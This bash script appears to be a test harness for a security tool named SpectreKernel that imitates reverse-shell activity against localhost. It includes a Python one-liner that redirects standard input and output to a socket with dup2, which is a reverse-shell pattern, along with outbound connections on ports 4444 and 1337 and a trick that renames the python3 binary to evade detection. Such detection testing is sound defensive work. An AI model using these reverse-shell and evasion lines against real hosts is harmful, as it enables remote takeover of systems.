#!/bin/bash
set -e

echo "========================================================================"
echo " ☣️ SPECTREKERNEL ADVERSARIAL REVERSE SHELL ATTACK HARNESS"
echo "========================================================================"

echo "[*] Vector 1A: Simulating Outbound C2 Connect (Port 4444)..."
python3 -c "import socket; s=socket.socket(); s.connect(('127.0.0.1',4444))" 2>/dev/null || true

echo "[*] Vector 1B: Simulating Stealthed Port 443 Stdio Redirection (dup2)..."
python3 -c "import socket, os; s=socket.socket(); s.connect(('127.0.0.1',443)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2)" 2>/dev/null || true

echo "[*] Vector 1C: Simulating Binary Renaming Evasion (/tmp/disguised_daemon)..."
if command -v cp &>/dev/null; then
    cp "$(which python3)" /tmp/disguised_daemon 2>/dev/null || true
    /tmp/disguised_daemon -c "import socket; s=socket.socket(); s.connect(('127.0.0.1', 1337))" 2>/dev/null || true
    rm -f /tmp/disguised_daemon 2>/dev/null || true
fi

echo "[*] Vector 1D: Executing Deterministic Python Assertion Engine..."
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
python3 "$SCRIPT_DIR/test_reverse_shell.py"

echo ""
echo "[✓] Reverse Shell Test Execution Complete."
